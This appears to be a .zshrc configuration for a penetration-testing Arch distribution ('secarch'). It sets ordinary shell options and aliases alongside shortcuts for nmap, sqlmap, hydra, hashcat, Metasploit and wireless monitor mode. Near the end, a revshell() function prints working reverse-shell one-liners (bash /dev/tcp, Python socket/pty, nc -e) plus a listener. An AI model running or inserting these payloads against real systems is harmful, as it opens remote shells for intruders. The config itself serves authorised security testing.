export ZSH="$HOME/.oh-my-zsh"
ZSH_THEME="agnoster"

plugins=(git zsh-autosuggestions zsh-syntax-highlighting sudo colored-man-pages extract history)

source $ZSH/oh-my-zsh.sh

export EDITOR="vim"
export VISUAL="vim"
export PAGER="less"
export LANG="en_US.UTF-8"
export LC_ALL="en_US.UTF-8"
export TERM="xterm-256color"
export PATH="$HOME/.local/bin:$HOME/bin:/usr/local/bin:$PATH"

PROMPT='%F{red}[secarch]%f %F{cyan}%n%f%F{white}@%f%F{green}%m%f %F{yellow}%~%f %# '

HISTFILE="$HOME/.zsh_history"
HISTSIZE=50000
SAVEHIST=50000
setopt HIST_IGNORE_DUPS HIST_IGNORE_SPACE SHARE_HISTORY APPEND_HISTORY INC_APPEND_HISTORY

bindkey "^[[A" history-search-backward
bindkey "^[[B" history-search-forward

alias ll='ls -lahF --color=auto'
alias la='ls -A'
alias ..='cd ..'
alias ...='cd ../..'
alias mkdir='mkdir -pv'
alias cp='cp -iv'
alias mv='mv -iv'
alias rm='rm -iv'
alias df='df -h'
alias free='free -h'
alias grep='grep --color=auto'

alias update='sudo pacman -Syu && yay -Syu'
alias install='sudo pacman -S'
alias remove='sudo pacman -Rns'
alias search='pacman -Ss'
alias cleanup='sudo pacman -Rns $(pacman -Qtdq) 2>/dev/null'

alias myip='curl -s ifconfig.me && echo'
alias localip="ip route get 1 | awk '{print \$NF;exit}'"
alias ports='ss -tulnp'
alias listen='sudo netstat -tulnp'
alias ping='ping -c 5'

alias tools='secarch-install-tools --list'
alias scan-tools='secarch-toolscanner --scan'
alias missing-tools='secarch-toolscanner --missing'
alias install-tools='sudo secarch-install-tools'

alias quickscan='sudo nmap -sV -sC -O'
alias fullscan='sudo nmap -sV -sC -O -p- --min-rate=5000'
alias udpscan='sudo nmap -sU --top-ports=200'
alias webscan='nikto -h'
alias dirscan='gobuster dir -w /usr/share/wordlists/dirb/common.txt -u'
alias sqli='sqlmap -u'

alias crack='hashcat -a 0'
alias brute='hydra'
alias wordlist='ls /usr/share/wordlists/'

alias msf='sudo msfconsole -q'
alias monitor-on='sudo airmon-ng start'
alias monitor-off='sudo airmon-ng stop'

alias tmux='tmux -2'
alias reload='source ~/.zshrc && echo "reloaded!"'
alias serve='python3 -m http.server'
alias genpass='openssl rand -base64 32'
alias sha='sha256sum'
alias now='date +"%Y-%m-%d %H:%M:%S"'

mkcd() { mkdir -p "$1" && cd "$1"; }

extract() {
    if [ -f "$1" ]; then
        case "$1" in
            *.tar.bz2) tar xjf "$1"  ;;
            *.tar.gz)  tar xzf "$1"  ;;
            *.tar.xz)  tar xJf "$1"  ;;
            *.zip)     unzip "$1"    ;;
            *.7z)      7z x "$1"     ;;
            *.rar)     unrar x "$1"  ;;
            *.gz)      gunzip "$1"   ;;
            *)         echo "ไม่รู้จักไฟล์: $1" ;;
        esac
    else
        echo "ไม่พบไฟล์: $1"
    fi
}

netscan() {
    local range="${1:-192.168.1.0/24}"
    sudo nmap -sn "$range" | grep "Nmap scan report"
}

b64enc() { echo -n "$1" | base64; }
b64dec() { echo -n "$1" | base64 -d; }

hashit() {
    echo -n "$1" | md5sum
    echo -n "$1" | sha1sum
    echo -n "$1" | sha256sum
}

revshell() {
    local ip="${1:-$(ip route get 1 | awk '{print $NF;exit}')}"
    local port="${2:-4444}"
    echo "bash:   bash -i >& /dev/tcp/$ip/$port 0>&1"
    echo "python: python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"$ip\",$port));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn(\"/bin/sh\")'"
    echo "nc:     nc -e /bin/sh $ip $port"
    echo "listen: nc -lvnp $port"
}

fastfetch 2>/dev/null || true